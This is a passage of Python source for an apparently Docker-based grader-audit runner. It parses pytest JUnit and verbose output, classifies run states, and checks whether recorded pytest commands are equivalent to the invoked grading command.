"""Runner: execute a task's grader inside the task's Docker image.

The CLI never modifies the task directory. It mounts the task read-only at
/ggate-task and the task's tests read-only at /tests, runs one fresh
container per probe, and parses pytest output into per-test verdicts.

NOTE (2026-11-15, Gate 1): Docker container execution is blocked on
this VM, so the approved backend is the chroot runner
(chroot_runner.py). This module is retained as an explicitly separate
Docker backend; its staging/JUnit/timeout fixes below mirror the
chroot backend's, but the Docker path is UNTESTED on this VM (the
daemon cannot start containers here) and must be re-validated before
any Docker-backed audit.

A probe result is one of:
  PASSED / FAILED / ERROR / SKIPPED / XFAIL / XPASS (per test)
plus a run-level status, one of:
  ok | setup_failed | timeout | collection_failed | no_tests |
  interrupted | invalid_invocation | infra_error
"ERROR" at the test level means pytest could not run the test
(collection error, import error, fixture error). That is an
environment/infra signal, not a grader verdict, and the checks treat
it as such (suspected, never a confirmed grader defect on its own).

Setup is a SEPARATE, CHECKED stage (Gate 1 Q2/Q6-A): the setup command
(oracle / noop / stub) runs first and its exit code is captured. If
setup fails, pytest NEVER runs and the result is setup_failed — a
failed oracle must not be followed by a pytest run whose failures
would then be misread as grader defects.

pytest results come from structured --junitxml reporting first
(Gate 1 Q6); the -v terminal parse is a fallback and supplies the
XFAIL/XPASS distinction, which JUnit cannot represent. Collection
failure, no tests, interruption, invalid invocation and timeout are
distinct run states (see classify_pytest_run).
"""

from __future__ import annotations

import ast
import configparser
import fnmatch
import json
import os
import re
import shlex
import shutil
import subprocess
import uuid
import xml.etree.ElementTree as ET

try:
    import tomllib
except ImportError:  # pragma: no cover - Python < 3.11 has no tomllib
    tomllib = None

# pytest -v emits lines like:
#   tests/test_outputs.py::test_foo PASSED [ 33%]
#   tests/test_outputs.py::test_bar FAILED [ 66%]
#   tests/test_outputs.py::test_x[hello world] PASSED [100%]
#   tests/test_outputs.py::test_a XFAIL (known bug) [ 25%]
#   tests/test_outputs.py::test_b XPASS (expected failure) [100%]
# The id is everything up to the verdict word that precedes the
# "[ NN%]" bracket (non-greedy, bracket-anchored, so ids containing
# spaces or verdict words inside parameters still parse — Gate 1 Q6-C).
# An optional "(reason)" may follow the verdict (Gate 1 re-run P1):
# XFAIL/XPASS reasons are real pytest output and must not make the
# line unparseable. NOTE: a STRICT xpass does NOT appear as XPASS in
# -v output — real pytest 8.4.1 prints it as FAILED (the strictness
# is recoverable only from JUnit, see parse_pytest_junit).
_VERDICT_RE = re.compile(
    r"^(.+?)\s+(PASSED|FAILED|ERROR|SKIPPED|XFAIL|XPASS)"
    r"(?:\s+\([^)]*\))?\s+\[\s*\d+%\]\s*$"
)

JUNIT_PATH = "/tmp/ggate-junit.xml"

RUN_STATES = (
    "ok", "setup_failed", "timeout", "collection_failed", "no_tests",
    "interrupted", "invalid_invocation", "infra_error",
)

DEFAULT_TIMEOUT_S = 600


class RunnerError(Exception):
    """Raised when the runner itself cannot run (docker missing, build fails)."""


# Linux per-argument limit (MAX_ARG_STRLEN, PAGE_SIZE * 32): a single
# argv element longer than this makes execve fail with E2BIG
# ("Argument list too long"). Gate 1 wave 15 / Fix 1: the
# expect-absent precheck joined 1,549 paths into one bash -c argument
# (193,264 bytes for dna-assembly) and Popen raised a bare OSError,
# killing the audit with no report. Every argv element this CLI
# builds is checked against this bound before exec (see
# _check_argv_lengths); over-long inputs fail closed as RunnerError
# with the offending command named, never as a bare OSError.
# The kernel limit counts the terminating NUL byte, so an element
# of exactly MAX_ARG_STRLEN payload bytes needs MAX_ARG_STRLEN + 1
# for execve and is rejected by the guards below (Gate 1 wave 16 /
# Fix 1, Q3: the old `n > MAX_ARG_STRLEN` check accepted exactly
# 131,072 payload bytes, which the kernel then refused with E2BIG).
MAX_ARG_STRLEN = 131072

# Safe working bound for a single built command string: half the
# kernel limit, so quoting, the bash -c wrapper, and the remaining
# argv elements leave ample margin.
SAFE_CMD_BYTES = 65536


def _check_argv_lengths(argv: list[str], what: str) -> None:
    """Fail closed when any argv element exceeds MAX_ARG_STRLEN.

    Raises RunnerError naming the command and the offending
    element's size, instead of letting execve/Popen raise a bare
    OSError [Errno 7] that callers cannot attribute. Lengths are
    measured in UTF-8 bytes, the unit the kernel limit applies to.
    The limit counts the terminating NUL byte, so an element of
    exactly MAX_ARG_STRLEN payload bytes needs MAX_ARG_STRLEN + 1
    for execve and is rejected here (Gate 1 wave 16 / Fix 1, Q3).
    """
    for el in argv:
        n = len(el.encode("utf-8", "surrogatepass"))
        if n + 1 > MAX_ARG_STRLEN:
            raise RunnerError(
                f"argv element too long for {what}: {n} bytes needs "
                f"{n + 1} bytes with the terminating NUL, over "
                f"MAX_ARG_STRLEN {MAX_ARG_STRLEN} (element starts "
                f"{el[:80]!r}); refusing to exec instead of failing "
                "with a bare OSError [Errno 7] Argument list too long"
            )


def docker_available() -> bool:
    return shutil.which("docker") is not None


def available() -> bool:
    """Interface alias so ggate.py can check either backend uniformly."""
    return docker_available()


def _normalise_test_id(tid: str) -> str:
    """Strip a leading ../ (pytest run from a WORKDIR) or / (absolute
    junit file path) so ids are stable across parsers and backends."""
    while tid.startswith("../"):
        tid = tid[3:]
    return tid.lstrip("/")


def parse_pytest_verbose(output: str) -> dict:
    """Parse `pytest -v` output into {test_id: verdict}.

    Verdicts are normalised: XFAIL -> FAILED is NOT done (xfail is an
    expected failure, i.e. the grader expects the solution to fail that
    test); XPASS -> PASSED is NOT done either. We keep the raw verdict and
    let the checks decide. Skipped tests are reported separately.
    """
    verdicts: dict[str, str] = {}
    for line in output.splitlines():
        m = _VERDICT_RE.match(line.strip())
        if m:
            verdicts[_normalise_test_id(m.group(1))] = m.group(2)
    return verdicts


def parse_pytest_junit(xml_text: str) -> dict | None:
    """Parse pytest --junitxml output.

    Returns {"verdicts": {test_id: verdict}, "test_ids": [...],
    "failures": {test_id: failure/error text}} or None if the XML is
    unparsable (caller treats that as "no JUnit available"). JUnit
    cannot represent XPASS distinctly (a non-strict xpass looks like a
    pass); merge_verdicts overlays the -v verdicts for XFAIL/XPASS.
    A STRICT xpass IS representable: pytest 8.4.1 writes it as a
    <failure> whose message starts with "[XPASS(strict)]" (real
    pytest output, verified 2026-11-15) — that becomes the distinct
    verdict "XPASS_STRICT", because the -v line for the same test says
    FAILED and the checks must not misread a strict xpass as an
    ordinary assertion failure (Gate 1 re-run Q2).
    """
    try:
        root = ET.fromstring(xml_text)
    except ET.ParseError:
        return None
    verdicts: dict[str, str] = {}
    failures: dict[str, str] = {}
    for tc in root.iter("testcase"):
        name = tc.get("name", "")
        file_attr = tc.get("file") or ""
        classname = tc.get("classname", "")
        if file_attr:
            # The file attribute is relative to pytest's rootdir,
            # which for `pytest /tests` is /tests itself — so a bare
            # "test_outputs.py" means /tests/test_outputs.py. Resolve
            # it against the /tests arg so the id matches the -v
            # parse (tests/test_outputs.py::test_x); otherwise the
            # merge keys the same test twice under two ids.
            path = os.path.normpath(os.path.join("/tests", file_attr))
        elif classname:
            # pytest < 8 emits no file attribute; the classname is the
            # dotted module path relative to rootdir (/tests), so
            # "test_outputs" means /tests/test_outputs.py.
            # pytest 8.4.1 also emits no file attribute; classname is
            # e.g. "tests.test_outputs" for `pytest /tests`.
            path = classname.replace(".", "/") + ".py"
            if not path.startswith("tests/"):
                path = "tests/" + path
        else:
            # A collection-error testcase has classname="" and name =
            # the module (e.g. "test_bad"): no file, no dotted path.
            # Keep it under "unknown" — classify_pytest_run detects
            # it as a collection error from its failure text.
            path = "unknown"
        tid = _normalise_test_id(f"{path}::{name}")
        verdict = "PASSED"
        for child in tc:
            if child.tag == "failure":
                text = (child.get("message") or "") + "\n" + (child.text or "")
                failures[tid] = text
                if (child.get("message") or "").startswith("[XPASS(strict)]"):
                    verdict = "XPASS_STRICT"
                else:
                    verdict = "FAILED"
            elif child.tag == "error":
                verdict = "ERROR"
                failures[tid] = (child.get("message") or "") + "\n" + (child.text or "")
            elif child.tag == "skipped":
                if child.get("type", "") == "pytest.xfail":
                    verdict = "XFAIL"
                else:
                    verdict = "SKIPPED"
        verdicts[tid] = verdict
    return {"verdicts": verdicts, "test_ids": sorted(verdicts),
            "failures": failures}


def merge_verdicts(junit: dict | None, verbose: dict) -> dict:
    """Merge structured JUnit verdicts with the -v parse.

    JUnit is primary. The -v parse supplies XFAIL/XPASS (which JUnit
    cannot represent) and any test JUnit missed. Ids are normalised in
    both parsers, so the union is keyed consistently. A JUnit
    XPASS_STRICT is NEVER overridden by the verbose parse: real
    pytest prints a strict xpass as FAILED in -v output, and only
    JUnit's "[XPASS(strict)]" failure message carries the distinction
    (Gate 1 re-run Q2).
    """
    merged: dict[str, str] = dict(junit["verdicts"]) if junit else {}
    for tid, verdict in verbose.items():
        if verdict in ("XFAIL", "XPASS"):
            merged[tid] = verdict
        elif tid not in merged:
            merged[tid] = verdict
    return merged


def run_summary(verdicts: dict) -> dict:
    counts = {"passed": 0, "failed": 0, "error": 0, "skipped": 0, "other": 0}
    for v in verdicts.values():
        if v == "PASSED":
            counts["passed"] += 1
        elif v == "FAILED":
            counts["failed"] += 1
        elif v == "ERROR":
            counts["error"] += 1
        elif v == "SKIPPED":
            counts["skipped"] += 1
        else:  # XFAIL / XPASS / XPASS_STRICT
            counts["other"] += 1
    return counts


def _junit_has_collection_error(junit: dict | None, output: str) -> bool:
    """True when the JUnit report or the terminal output shows a
    collection failure. Real pytest 8.4.1 writes a collection error
    as a testcase with an <error> child whose message is
    "collection failure" (verified 2026-11-15) and prints
    "ERROR collecting <file>" on the terminal. Either signal is
    enough: a collection error means no test was genuinely run, even
    though the JUnit report is nonempty (Gate 1 re-run Q1)."""
    if "ERROR collecting" in output:
        return True
    if junit is not None:
        for text in (junit.get("failures") or {}).values():
            if "collection failure" in text or "ERROR collecting" in text:
                return True
    return False


def classify_pytest_run(pytest_rc: int | None, junit: dict | None,
                        verbose_verdicts: dict, output: str) -> tuple[str, str]:
    """Classify a pytest execution into (status, collection_status).

    pytest_rc is None when pytest never ran (setup failed; caller sets
    setup_failed itself). A run is "ok" only when tests were actually
    collected and executed — a collection failure is NEVER "ok", even
    though the word ERROR appears in its log (Gate 1 Q6-B).

    EXIT CODES AND COLLECTION INDICATORS ARE CHECKED BEFORE any
    nonempty JUnit report is accepted (Gate 1 re-run Q1): the old
    code returned "ok" for any nonempty JUnit, so a collection error
    (rc 2, one JUnit entry) or an interruption (rc 2) or an internal
    error (rc 3) or an invalid invocation (rc 4) was classified as a
    valid grading run. Only exit codes 0 and 1 normally qualify for
    completed grading.
    """
    if pytest_rc is None:
        return "infra_error", "not_attempted"
    # Collection-error indicators first: they defeat a nonempty JUnit.
    if _junit_has_collection_error(junit, output):
        return "collection_failed", "failed"
    if pytest_rc == 2:
        # The exit code is the authoritative interruption signal:
        # pytest always exits 2 when interrupted. A substring
        # search for "KeyboardInterrupt" in the output is NOT used
        # — it false-positives on every CalledProcessError
        # traceback, whose printed subprocess.py source contains
        # the comment "Including KeyboardInterrupt" (that is what
        # misclassified the acl metadata stub probe as interrupted
        # in the Wave 2 smoke test: 8 failed, 1 passed, rc 1).
        return "interrupted", "failed"
    if pytest_rc == 3:
        return "infra_error", "failed"
    if pytest_rc == 4:
        return "invalid_invocation", "failed"
    if pytest_rc == 5:
        # No tests collected. A nonempty JUnit alongside rc 5 is
        # contradictory evidence, not a valid run.
        if junit is not None and junit["test_ids"]:
            return "collection_failed", "failed"
        return "no_tests", "no_tests"
    if pytest_rc not in (0, 1):
        # Nonstandard exit codes (137 SIGKILL, 139 SIGSEGV, 143
        # SIGTERM, 255, ...) are infrastructure failures, never a
        # valid grading run — even when a JUnit report exists
        # (Gate 1 round-3 Q1: the old code accepted the JUnit first
        # and only checked the exit code afterwards, so rc 137/139/
        # 143/255 with a nonempty JUnit were classified "ok").
        return "infra_error", "failed"
    if junit is not None:
        if junit["test_ids"]:
            return "ok", "ok"
        # JUnit exists but collected nothing.
        if "no tests ran" in output:
            return "no_tests", "no_tests"
        return "collection_failed", "failed"
    if verbose_verdicts:
        return "ok", "ok"
    if "no tests ran" in output:
        return "no_tests", "no_tests"
    return "infra_error", "failed"


def expected_test_inventory(test_files: list[str],
                            tests_root: str | None = None) -> set[str]:
    """The test ids pytest SHOULD collect, from the test files
    themselves (AST, no execution): top-level `test_*` functions and
    `test_*` methods of `Test*` classes (pytest's default collection
    rules). Ids are `tests/<file>::<name>`, matching the normalised
    parser output. A file that fails to parse contributes nothing
    (the parse failure itself is recorded by the caller, not here).

    Hardening (2026-12-07, lane 2 finding 6): the walk now also
    sees `async def` tests and `Test*` classes nested inside other
    `Test*` classes — the old FunctionDef-only, two-level walk
    computed an EMPTY inventory for async-only or nested graders,
    which silently disabled the caller's collection verification
    (`if expected:`). When tests_root is given, a file's id path
    is its path relative to that root (`tests/sub/test_x.py::...`),
    matching the ids the parsers produce for nested test files;
    without it, the legacy basename form is kept.
    """
    import ast
    expected: set[str] = set()
    for path in test_files:
        try:
            with open(path) as f:
                tree = ast.parse(f.read())
        except (OSError, SyntaxError):
            continue
        if tests_root is not None:
            rel = os.path.relpath(path, tests_root)
            if rel.startswith(".."):
                rel = os.path.basename(path)
            file_id = "tests/" + rel.replace(os.sep, "/")
        else:
            file_id = f"tests/{os.path.basename(path)}"
        _inventory_from_scope(tree.body, file_id, (), expected)
    return expected


def _inventory_from_scope(body, file_id: str,
                          class_chain: tuple, expected: set) -> None:
    """Collect expected ids from one scope: `test_*` functions
    (sync or async) at module level, and `test_*` methods of
    `Test*` classes, recursing into nested `Test*` classes with
    the enclosing class chain in the id."""
    import ast
    for node in body:
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
            if node.name.startswith("test_"):
                if class_chain:
                    expected.add(
                        f"{file_id}::{'::'.join(class_chain)}"
                        f"::{node.name}")
                else:
                    expected.add(f"{file_id}::{node.name}")
        elif isinstance(node, ast.ClassDef) \
                and node.name.startswith("Test"):
            _inventory_from_scope(
                node.body, file_id, class_chain + (node.name,),
                expected)


def check_inventory(collected_ids: list[str],
                    expected_ids: set[str]) -> dict:
    """Compare collected test ids against the expected inventory
    (Gate 1 re-run Q1/Q6: the runner must independently verify the
    collected test IDs match the expected inventory). Parameterised
    ids (`test_x[param]`) are compared by their base id. Returns
    {"missing": [...], "unexpected": [...]}. A missing expected test
    means the collection was incomplete (the run must NOT be treated
    as a valid grading run); an unexpected id is recorded but does
    not by itself invalidate the run.
    """
    collected_base = {tid.split("[", 1)[0] for tid in collected_ids}
    return {
        "missing": sorted(expected_ids - collected_base),
        "unexpected": sorted(collected_base - expected_ids),
    }


def parse_collect_only_output(output: str) -> list[str]:
    """Test ids from `pytest --collect-only -q` output (Gate 1
    round-3 Q6C). Collect-only -q prints one line per collected test,
    e.g. `tests/test_outputs.py::test_x[param]` (or, when pytest's
    rootdir is /tests itself, the bare `test_outputs.py::test_x` —
    normalised here to the canonical `tests/...` form the JUnit and
    -v parsers produce). Header, summary ("N tests collected"), and
    warning lines contain no "::" node id and are ignored. A line
    carrying a verdict word is never a collect-only id."""
    ids: list[str] = []
    for raw in output.splitlines():
        line = raw.strip()
        if "::" not in line:
            continue
        if re.search(r"\s(PASSED|FAILED|ERROR|SKIPPED|XFAIL|XPASS)\b",
                     line):
            continue
        node = _normalise_test_id(line)
        file_part = node.split("::", 1)[0]
        if "/" not in file_part:
            # Bare filename (rootdir == /tests): canonicalise to
            # tests/<file> so it compares equal to the JUnit ids.
            node = "tests/" + node
        ids.append(node)
    return sorted(set(ids))


def check_inventory_exact(collected_ids: list[str],
                          expected_ids: set[str] | list[str]) -> dict:
    """Exact full-id inventory comparison (Gate 1 round-3 Q6C): the
    collected ids must equal the collect-only inventory exactly — no
    base-name collapsing, so a missing parameterised case is a real
    miss, and an unexpected id means collection differed between two
    identical invocations. Returns {"missing": [...],
    "unexpected": [...]}."""
    collected = set(collected_ids)
    expected = set(expected_ids)
    return {"missing": sorted(expected - collected),
            "unexpected": sorted(collected - expected)}


# Lines in run-tests.sh that are known tooling boilerplate (they set
# up the runner environment, not the grading input): apt installs,
# the uv installer, sourcing the uv env / the task venv, creating
# the venv. Anything else must be classified as a preparation step
# or reported unparsed — a grading-preparation step must never be
# silently skipped (Gate 1 round-3 Q6A).
_RUN_TESTS_BOILERPLATE_RES = (
    re.compile(r"^apt-get\b"),
    re.compile(r"^curl\b.*install\.sh"),
    re.compile(r"^source\s+"),
    re.compile(r"^uv\s+venv\b"),
)


def _generator_seed_state(script_path: str) -> dict:
    """Inspect a data-generation script for seeded vs unseeded
    randomness (Gate 1 round-3 Q6A). Returns {"seeded": bool|None,
    "randomness": "none"|"seeded"|"unseeded", "evidence": [...]}.
    Seeded = a seed call is present; unseeded = an RNG is used with
    no seed call anywhere in the file (the pandas-sql-query case:
    random.choice/randint/uniform, no random.seed)."""
    try:
        with open(script_path) as f:
            text = f.read()
    except OSError:
        return {"seeded": None, "randomness": "unknown",
                "evidence": ["generator script unreadable"]}
    seed = re.search(
        r"(random\.seed|np\.random\.seed|numpy\.random\.seed|"
        r"random\.Random\s*\()", text)
    rng = re.findall(
        r"(random\.(choice|randint|uniform|random|sample|shuffle)|"
        r"np\.random\.|numpy\.random\.)", text)
    if not rng:
        return {"seeded": None, "randomness": "none", "evidence": []}
    if seed:
        return {"seeded": True, "randomness": "seeded",
                "evidence": [f"seed call: {seed.group(0)}"]}
    used = sorted({m[0] for m in rng})
    return {"seeded": False, "randomness": "unseeded",
            "evidence": [f"unseeded RNG use: {', '.join(used)}"]}


# pytest options that change WHICH tests run or how failures are
# reported as a suite outcome (Gate 1 round-5 Q6): if the task's
# recorded native pytest command selects tests or changes failure
# behaviour with one of these, the CLI's invoked grading command
# (python3 -m pytest /tests -v --junitxml=... -p no:cacheprovider)
# does NOT reproduce it, and the two runs are not equivalent.
# Cosmetic options (-v, -q, -rA, --tb, -p no:cacheprovider) do not
# change which tests run and are not listed here.
_SELECTION_OPTIONS = (
    "-k", "-m", "--deselect", "--ignore", "-x", "--exitfirst",
    "--maxfail", "--lf", "--ff", "--co", "--collect-only",
    "--runxfail", "--stepwise",
)
# Selection options that take a following value (so the parser can
# skip it rather than mistaking it for a target).
_SELECTION_OPTIONS_WITH_VALUE = ("-k", "-m", "--deselect", "--ignore",
                                 "--maxfail")
# Cosmetic long options (Gate 1 round-6 Q6): output formatting only.
# --tb/--junitxml/--color take a value (separate or --opt=value);
# --verbose/--quiet are bare. --plugin is cosmetic ONLY for the value
# the CLI itself passes ("no:cacheprovider"); any other plugin value
# changes which plugins load. Any other long option is NOT cosmetic:
# the parser fails closed and records it as unreproduced.
_COSMETIC_LONG_WITH_VALUE = ("--tb", "--junitxml", "--color", "--plugin")
_COSMETIC_LONG_BARE = ("--verbose", "--quiet")
# Cosmetic short-option characters (bare flags inside a short cluster).
_COSMETIC_SHORT_BARE = ("v", "q", "l")


def pytest_command_equivalence(recorded_command: str | None,
                               task_dir: str,
                               collect_fn=None,
                               collect_set_fn=None) -> dict:
    """Validate that the recorded native pytest command from
    run-tests.sh is equivalent to the CLI's invoked grading command
    (Gate 1 round-5 Q6): `python3 -m pytest /tests -v
    --junitxml=<path> -p no:cacheprovider`. Equivalence is judged on
    the command's MEANING, not its stored string: the recorded target
    and the selected options must match what the CLI actually runs.

    Returns {"equivalent": bool, "recorded_command": ...,
    "recorded_target": ..., "recorded_targets": [...],
    "invoked_target": "/tests",
    "unreproduced_options": [...], "reason": ...}.
    - No recorded command -> not equivalent (nothing to compare).
    - Every positional target is checked (Gate 1 round-7 Q6): the
      recorded command must grade exactly the test files pytest
      collects under /tests, enumerated RECURSIVELY (test_*.py and
      *_test.py). A directory, file or node id selecting a subset,
      a duplicate target, or a target contained in another target
      is non-equivalent unless genuine equivalence is established.
      Node ids (file::test) are never equivalent to the CLI's
      whole-directory run.
    - Any selection/failure-behaviour option in the recorded command
      (-k, -m, --deselect, --ignore, -x, --maxfail, --lf, --ff,
      --co, --runxfail, --stepwise) that the invoked command does
      not reproduce makes the commands non-equivalent.
    Option parsing (Gate 1 round-6 Q6): long options are recognized
    in both --opt value and --opt=value forms, short options with
    attached values (-kpass, -mslow) and inside clusters (-vk), and
    unknown options fail closed as unreproduced rather than being
    silently ignored. -p/--plugin is cosmetic only for the value the
    CLI itself passes (no:cacheprovider).
    collect_fn (Gate 1 round-10 Q6 P0-1): optional callable
    rel -> True | False | None deciding whether an explicitly named
    nonstandard .py file collects tests. True = pytest collects >=1
    test from the file, False = provably collects none, None =
    unprovable (fail closed). When collect_fn is None, any such file
    fails closed WITHOUT executing anything — there is no host-side
    pytest collection of task-controlled code in this module anymore;
    the chroot backend supplies chroot_runner.chroot_collects_tests,
    which collects inside a discarded probe copy of the built image.
    collect_set_fn (Gate 1 round-12 Q6 / P0-2 layer 2): optional
    callable target_arg -> set of collected node ids | None, where
    target_arg is "/tests" or "/tests/<rel>". When provided, the
    recorded command's collected set (the union over its targets)
    is compared against the whole-directory collected set: either
    side None fails closed, differing sets are non-equivalent
    (the diff is in the reason), equal sets plus no unreproduced
    options are equivalent. The duplicate/subset-target and
    node-id rejections still run first, and every explicit target
    is still validated to exist and resolve before the comparison.
    When None, the (config-aware) file-level inventory path is
    used. The production supplier is
    chroot_runner.chroot_collect_set, which collects inside a
    discarded probe copy of the built image.
    Config addopts (Gate 1 round-14 Q6 / P0-1): the effective
    config file's addopts apply to BOTH runs, but not identically:
    --ignore / --ignore-glob are modelled precisely (explicit file
    arguments bypass them while directory collection respects
    them), -k / -m / --deselect / --runxfail and output-only tokens
    filter or behave identically in both runs, and every other
    selection/failure token (-x, --maxfail, --lf, --ff, --stepwise,
    --collect-only, config redirections, other plugins, unknown
    options) fails closed with an explicit reason.
    The assessment is recorded in the grading-preparation record
    (grader_setup) and in the audit report; it is a fidelity note,
    not a hard gate — no frozen task is non-equivalent (verified by
    the wave-5 recount), and a future non-equivalent task must be
    visible in the record rather than silently run as if equivalent.
    """
    if not recorded_command:
        return {"equivalent": False, "recorded_command": None,
                "recorded_target": None, "invoked_target": "/tests",
                "unreproduced_options": [],
                "reason": "no pytest command recorded in run-tests.sh"}
    cmd = recorded_command.strip()
    if cmd.startswith("uv run "):
        cmd = cmd[len("uv run "):]
    try:
        import shlex
        tokens = shlex.split(cmd)
    except ValueError:
        tokens = cmd.split()
    if not tokens or tokens[0] != "pytest":
        return {"equivalent": False, "recorded_command": recorded_command,
                "recorded_target": None, "invoked_target": "/tests",
                "unreproduced_options": [],
                "reason": f"recorded command is not a pytest "
                          f"invocation: {recorded_command!r}"}
    targets: list[str] = []
    unreproduced: list[str] = []
    i = 1
    while i < len(tokens):
        tok = tokens[i]
        if tok == "--":
            # End of options: the rest are positional (targets).
            # Every one is recorded — additional targets are never
            # ignored (Gate 1 round-7 Q6).
            targets.extend(tokens[i + 1:])
            break
        if tok.startswith("--"):
            # Long option: split --name=value (Gate 1 round-6 Q6:
            # the old parser only recognized the name as a separate
            # token, so --ignore=..., --maxfail=1 and --deselect=...
            # silently passed as cosmetic).
            if "=" in tok:
                name, value = tok.split("=", 1)
            else:
                name, value = tok, None
            if name in _SELECTION_OPTIONS:
                unreproduced.append(name)
                if name in _SELECTION_OPTIONS_WITH_VALUE \
                        and value is None:
                    i += 2
                    continue
                i += 1
                continue
            if name == "--plugin":
                # Cosmetic only for the value the CLI itself passes;
                # any other plugin value changes which plugins load.
                if value is None:
                    pvalue = tokens[i + 1] \
                        if i + 1 < len(tokens) else None
                    i += 2
                else:
                    pvalue = value
                    i += 1
                if pvalue != "no:cacheprovider":
                    unreproduced.append(name)
                continue
            if name in _COSMETIC_LONG_WITH_VALUE:
                if value is None:
                    i += 2
                    continue
                i += 1
                continue
            if name in _COSMETIC_LONG_BARE:
                i += 1
                continue
            # Unknown long option: fail closed — it may change which
            # tests run or how they are reported.
            unreproduced.append(name)
            i += 1
            continue
        if tok.startswith("-") and len(tok) > 1:
            # Short cluster (Gate 1 round-6 Q6: the old parser only
            # recognized separate short options, so an attached
            # expression like -kpass silently passed as cosmetic).
            j = 1
            consumed_next = False
            while j < len(tok):
                ch = tok[j]
                if ch in _COSMETIC_SHORT_BARE:
                    j += 1
                    continue
                if ch == "r":
                    # Summary chars: attached rest, or the next
                    # token.
                    if j + 1 >= len(tok):
                        consumed_next = True
                    j = len(tok)
                    continue
                if ch == "p":
                    # Plugin: attached rest, or the next token; only
                    # no:cacheprovider matches the CLI's invocation.
                    if j + 1 < len(tok):
                        pvalue = tok[j + 1:]
                    elif i + 1 < len(tokens):
                        pvalue = tokens[i + 1]
                        consumed_next = True
                    else:
                        pvalue = None
                    if pvalue != "no:cacheprovider":
                        unreproduced.append("-p")
                    j = len(tok)
                    continue
                if ch in ("k", "m"):
                    # Selection expression: attached rest, or the
                    # next token.
                    unreproduced.append("-" + ch)
                    if j + 1 >= len(tok):
                        consumed_next = True
                    j = len(tok)
                    continue
                if ch == "x":
                    unreproduced.append("-x")
                    j += 1
                    continue
                # Any other short option (-s, -o, -W, -c, ...):
                # fail closed — it may change execution behaviour.
                unreproduced.append("-" + ch)
                j += 1
                continue
            i += 2 if consumed_next else 1
            continue
        targets.append(tok)
        i += 1
    return _validate_pytest_targets(
        recorded_command, targets, unreproduced, task_dir,
        collect_fn=collect_fn, collect_set_fn=collect_set_fn)


# pytest's default collection patterns and default norecursedirs
# (pytest docs: python_files defaults to test_*.py and *_test.py;
# norecursedirs defaults to '*.egg', '.*', '_darcs', 'build', 'CVS',
# 'dist', 'node_modules', 'venv', '{arch}').
_DEFAULT_PYTHON_FILES = ("test_*.py", "*_test.py")
_DEFAULT_NORECURSEDIRS = frozenset({
    "*.egg", ".*", "_darcs", "build", "CVS", "dist", "node_modules",
    "venv", "{arch}",
})
# Config-file precedence within one directory, per pytest's inifile
# lookup (pytest.ini > .pytest.ini > pyproject.toml > tox.ini >
# setup.cfg). Selection is SINGLE-FILE (Gate 1 round-13 Q6 / P0):
# the first file that counts wins and BOTH options come from it —
# a lower-priority file is never consulted to fill in an option
# the selected file omits.
_PYTEST_CONFIG_FILES = ("pytest.ini", ".pytest.ini", "pyproject.toml",
                        "tox.ini", "setup.cfg")


class _PytestConfigIndeterminate(Exception):
    """Raised when pytest's effective configuration file cannot be
    established (Gate 1 round-13 Q6 / P0): a candidate file is
    unreadable or unparseable (pytest itself errors on those), a
    setup.cfg carries a bare [pytest] section (pytest fails on
    that — change to [tool:pytest]), or a pyproject.toml is present
    but tomllib is unavailable so its [tool.pytest.ini_options]
    table cannot be inspected. The caller fails closed rather than
    claiming equivalence on an inventory pytest would not use."""


def _pytest_config_dict(path: str) -> dict | None:
    """The pytest option dict a candidate config file defines, per
    pytest's load_config_dict_from_file (Gate 1 round-13 Q6 / P0):
    - pytest.ini: ALWAYS the source of configuration, even when
      empty or sectionless ({} when no [pytest] section) — verified
      against real pytest: a zero-byte pytest.ini and a sectionless
      pytest.ini both beat a pyproject.toml defining python_files.
    - .pytest.ini: a config source ONLY when it carries a [pytest]
      section. An empty or sectionless .pytest.ini does NOT count
      (Gate 1 round-14 Q6 / P0-2): pytest 8.4.1's
      load_config_dict_from_file applies the unconditional
      empty-file exception by exact name (filepath.name ==
      "pytest.ini", findpaths.py L94-98), so an empty .pytest.ini
      returns None and selection falls through to the next file —
      a lower-priority pyproject.toml defining broader python_files
      is then selected (verified live: empty/sectionless
      .pytest.ini plus a broader pyproject.toml collects the extra
      file and the whole-directory run fails).
    - pyproject.toml: only when it parses and carries a
      [tool.pytest.ini_options] table (that table's dict).
    - tox.ini: only when it parses and carries a [pytest] section.
    - setup.cfg: only when it parses and carries a [tool:pytest]
      section; a bare [pytest] section without [tool:pytest] is a
      hard pytest failure, not a config.
    Returns None when the file does not count as a pytest config
    file. Raises _PytestConfigIndeterminate when the file is
    unreadable or unparseable, or when a pyproject.toml is present
    but tomllib is unavailable. Values are strings (ini files) or
    strings/lists (toml); the caller normalises them via
    _config_option. Interpolation is off: a value containing '%'
    is data, not a substitution."""
    filename = os.path.basename(path)
    if filename == "pyproject.toml":
        if tomllib is None:
            raise _PytestConfigIndeterminate(
                f"pyproject.toml {path!r} is present but tomllib is "
                "unavailable, so its [tool.pytest.ini_options] "
                "table cannot be inspected")
        try:
            with open(path, "rb") as f:
                data = tomllib.load(f)
        except Exception as exc:  # noqa: BLE001 - unreadable/unparseable
            raise _PytestConfigIndeterminate(
                f"pyproject.toml {path!r} is unreadable or "
                f"unparseable: {exc}") from exc
        tool = data.get("tool")
        if not isinstance(tool, dict):
            return None
        pytest_table = tool.get("pytest")
        if not isinstance(pytest_table, dict):
            return None
        ini_options = pytest_table.get("ini_options")
        if not isinstance(ini_options, dict):
            return None
        return dict(ini_options)
    try:
        with open(path, "r", encoding="utf-8") as f:
            text = f.read()
    except Exception as exc:  # noqa: BLE001 - unreadable config
        raise _PytestConfigIndeterminate(
            f"pytest config file {path!r} is unreadable: {exc}") from exc
    parser = configparser.ConfigParser(interpolation=None)
    try:
        parser.read_string(text, source=path)
    except Exception as exc:  # noqa: BLE001 - unparseable config
        raise _PytestConfigIndeterminate(
            f"pytest config file {path!r} is unparseable: {exc}") from exc
    if filename == "setup.cfg":
        if parser.has_section("tool:pytest"):
            return dict(parser["tool:pytest"])
        if parser.has_section("pytest"):
            raise _PytestConfigIndeterminate(
                f"setup.cfg {path!r} carries a bare [pytest] "
                "section; pytest fails on that (change to "
                "[tool:pytest])")
        return None
    if parser.has_section("pytest"):
        return dict(parser["pytest"])
    if filename == "pytest.ini":
        return {}
    return None


def _config_option(config: dict, option: str) -> list[str] | None:
    """One option from a parsed pytest config dict (Gate 1
    round-13 Q6 / P0): a string is space-separated, a list is used
    as-is; any other type, or an absent option, is None — the
    caller then uses pytest's default for that option."""
    if option not in config:
        return None
    value = config[option]
    if isinstance(value, str):
        return value.split()
    if isinstance(value, list):
        return [str(item) for item in value]
